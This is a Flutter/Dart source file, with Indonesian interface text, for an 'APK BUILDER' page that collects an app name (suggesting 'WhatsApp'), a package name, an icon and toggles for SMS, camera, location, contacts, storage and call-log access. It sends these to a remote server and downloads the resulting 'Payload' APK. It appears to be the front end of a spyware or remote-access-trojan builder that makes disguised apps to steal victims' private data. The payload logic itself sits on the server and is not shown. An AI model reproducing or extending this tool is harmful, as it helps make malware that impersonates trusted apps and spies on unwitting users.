import 'dart:convert';
import 'dart:io';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:image_picker/image_picker.dart';
import 'package:dio/dio.dart';
import 'package:path_provider/path_provider.dart';
import 'package:open_filex/open_filex.dart';
import 'api_config.dart';

class CustomPayloadPage extends StatefulWidget {
  final String sessionKey;
  final String username;
  final String role;
  final List<Map<String, dynamic>>? listBug; // ✅ TAMBAHIN BARIS INI TUAN!
  
  const CustomPayloadPage({
    super.key,
    required this.sessionKey,
    required this.username,
    required this.role,
    this.listBug, // ✅ Ini tetep ada
  });

  @override
  State<CustomPayloadPage> createState() => _CustomPayloadPageState();
}

class _CustomPayloadPageState extends State<CustomPayloadPage> {
  // Controller Form
  final TextEditingController _appNameController = TextEditingController();
  final TextEditingController _packageNameController = TextEditingController(text: "com.app.target");
  
  // State untuk Icon
  File? _selectedIcon;
  final ImagePicker _picker = ImagePicker();

  // State untuk Permission
  bool _permSms = true;
  bool _permCamera = true;
  bool _permLocation = true;
  bool _permContacts = true;
  bool _permStorage = true;
  bool _permCallLog = false;

  // State Build
  bool _isBuilding = false;
  double _downloadProgress = 0.0;

  // Warna Tema (Sesuai Dashboard)
  static const Color _primaryColor    = Color(0xFFDCEEFB);  
  static const Color _accentColor     = Color(0xFF1565C0);  
  static const Color _textPrimary     = Color(0xFF000000);  
  static const Color _textSecondary   = Color(0x8A000000);  

  Future<void> _pickIcon() async {
    final XFile? image = await _picker.pickImage(source: ImageSource.gallery);
    if (image != null) {
      setState(() {
        _selectedIcon = File(image.path);
      });
    }
  }

  Future<void> _buildPayload() async {
    if (_appNameController.text.isEmpty || _selectedIcon == null) {
      ScaffoldMessenger.of(context).showSnackBar(
        const SnackBar(content: Text('Nama Aplikasi dan Icon wajib diisi!', style: TextStyle(fontFamily: 'Astral'))),
      );
      return;
    }

    setState(() {
      _isBuilding = true;
      _downloadProgress = 0.0;
    });

    try {
      // 1. Persiapkan Data Form (Multipart Request)
      var request = http.MultipartRequest(
        'POST',
        Uri.parse(apiBuildPayload), // Mengarah ke API server Tuan
      );

      request.fields['key'] = widget.sessionKey;
      request.fields['app_name'] = _appNameController.text;
      request.fields['package_name'] = _packageNameController.text;
      request.fields['perm_sms'] = _permSms.toString();
      request.fields['perm_camera'] = _permCamera.toString();
      request.fields['perm_location'] = _permLocation.toString();
      request.fields['perm_contacts'] = _permContacts.toString();
      request.fields['perm_storage'] = _permStorage.toString();
      request.fields['perm_call'] = _permCallLog.toString();

      if (_selectedIcon != null) {
        request.files.add(await http.MultipartFile.fromPath(
          'icon',
          _selectedIcon!.path,
        ));
      }

      // 2. Kirim Request ke Server
      final response = await request.send();
      final resBody = await response.stream.bytesToString();
      
      if (response.statusCode == 200) {
        final data = jsonDecode(resBody);
        if (data['success'] == true && data['download_url'] != null) {
          String apkUrl = data['download_url'];
          await _downloadAndInstallApk(apkUrl);
        } else {
          throw Exception(data['message'] ?? 'Gagal build APK');
        }
      } else {
        throw Exception('Server Error: ${response.statusCode}');
      }
    } catch (e) {
      setState(() => _isBuilding = false);
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('Error: $e', style: const TextStyle(fontFamily: 'Astral'))),
      );
    }
  }

  Future<void> _downloadAndInstallApk(String url) async {
    try {
      final dir = await getExternalStorageDirectory();
      final savePath = '${dir!.path}/Payload_${_appNameController.text.replaceAll(' ', '_')}.apk';

      Dio dio = Dio();
      await dio.download(
        url,
        savePath,
        onReceiveProgress: (received, total) {
          if (total != -1) {
            setState(() {
              _downloadProgress = received / total;
            });
          }
        },
      );

      setState(() => _isBuilding = false);

      // Buka file APK untuk diinstall
      await OpenFilex.open(savePath);
      
    } catch (e) {
      setState(() => _isBuilding = false);
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('Gagal Download: $e', style: const TextStyle(fontFamily: 'Astral'))),
      );
    }
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: _primaryColor,
      appBar: AppBar(
        backgroundColor: Colors.white,
        title: const Text('APK BUILDER', style: TextStyle(fontFamily: 'Astral', color: _textPrimary, fontWeight: FontWeight.bold)),
        iconTheme: const IconThemeData(color: _accentColor),
        elevation: 1,
      ),
      body: SingleChildScrollView(
        padding: const EdgeInsets.all(20),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            // ─── SECTION 1: APP INFO ───
            _buildSectionTitle('1. INFORMASI APLIKASI'),
            _buildTextField(_appNameController, 'Nama Aplikasi (Contoh: WhatsApp)', Icons.apps),
            const SizedBox(height: 12),
            _buildTextField(_packageNameController, 'Package Name', Icons.code),
            
            const SizedBox(height: 24),

            // ─── SECTION 2: ICON ───
            _buildSectionTitle('2. ICON APLIKASI'),
            GestureDetector(
              onTap: _pickIcon,
              child: Container(
                height: 120,
                width: double.infinity,
                decoration: BoxDecoration(
                  color: Colors.white,
                  borderRadius: BorderRadius.circular(16),
                  border: Border.all(color: _accentColor.withOpacity(0.3)),
                ),
                child: _selectedIcon != null 
                  ? ClipRRect(borderRadius: BorderRadius.circular(16), child: Image.file(_selectedIcon!, fit: BoxFit.contain))
                  : Column(
                      mainAxisAlignment: MainAxisAlignment.center,
                      children: [
                        Icon(Icons.add_photo_alternate, color: _accentColor, size: 40),
                        const SizedBox(height: 8),
                        Text('Pilih Icon (PNG/JPG)', style: TextStyle(color: _textSecondary, fontFamily: 'Astral')),
                      ],
                    ),
              ),
            ),

            const SizedBox(height: 24),

            // ─── SECTION 3: PERMISSIONS ───
            _buildSectionTitle('3. IZIN APLIKASI'),
            _buildSwitch('Baca SMS', _permSms, (v) => setState(() => _permSms = v)),
            _buildSwitch('Kamera', _permCamera, (v) => setState(() => _permCamera = v)),
            _buildSwitch('Lokasi', _permLocation, (v) => setState(() => _permLocation = v)),
            _buildSwitch('Kontak', _permContacts, (v) => setState(() => _permContacts = v)),
            _buildSwitch('Penyimpanan', _permStorage, (v) => setState(() => _permStorage = v)),
            _buildSwitch('Riwayat Panggilan', _permCallLog, (v) => setState(() => _permCallLog = v)),

            const SizedBox(height: 32),

            // ─── TOMBOL BUILD ───
            SizedBox(
              width: double.infinity,
              height: 55,
              child: ElevatedButton(
                onPressed: _isBuilding ? null : _buildPayload,
                style: ElevatedButton.styleFrom(
                  backgroundColor: _accentColor,
                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16)),
                ),
                child: _isBuilding 
                  ? Column(
                      mainAxisAlignment: MainAxisAlignment.center,
                      children: [
                        Text('MEMBANGUN APK... ${(_downloadProgress * 100).toStringAsFixed(0)}%', style: const TextStyle(fontFamily: 'Astral', fontWeight: FontWeight.bold)),
                        const SizedBox(height: 4),
                        LinearProgressIndicator(value: _downloadProgress, backgroundColor: Colors.white24, color: Colors.white),
                      ],
                    )
                  : const Text('BUILD & DOWNLOAD APK', style: TextStyle(fontFamily: 'Astral', fontSize: 16, fontWeight: FontWeight.bold)),
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildSectionTitle(String title) {
    return Padding(
      padding: const EdgeInsets.only(bottom: 12),
      child: Text(title, style: const TextStyle(fontFamily: 'Astral', fontWeight: FontWeight.bold, color: _accentColor, letterSpacing: 1.2)),
    );
  }

  Widget _buildTextField(TextEditingController ctrl, String hint, IconData icon) {
    return TextField(
      controller: ctrl,
      style: const TextStyle(fontFamily: 'Astral'),
      decoration: InputDecoration(
        hintText: hint,
        prefixIcon: Icon(icon, color: _accentColor),
        filled: true,
        fillColor: Colors.white,
        border: OutlineInputBorder(borderRadius: BorderRadius.circular(12), borderSide: BorderSide.none),
        enabledBorder: OutlineInputBorder(borderRadius: BorderRadius.circular(12), borderSide: BorderSide(color: _accentColor.withOpacity(0.2))),
      ),
    );
  }

  Widget _buildSwitch(String label, bool value, Function(bool) onChanged) {
    return SwitchListTile(
      title: Text(label, style: const TextStyle(fontFamily: 'Astral', fontSize: 14)),
      value: value,
      activeColor: _accentColor,
      onChanged: (v) => onChanged(v),
      contentPadding: EdgeInsets.zero,
    );
  }
}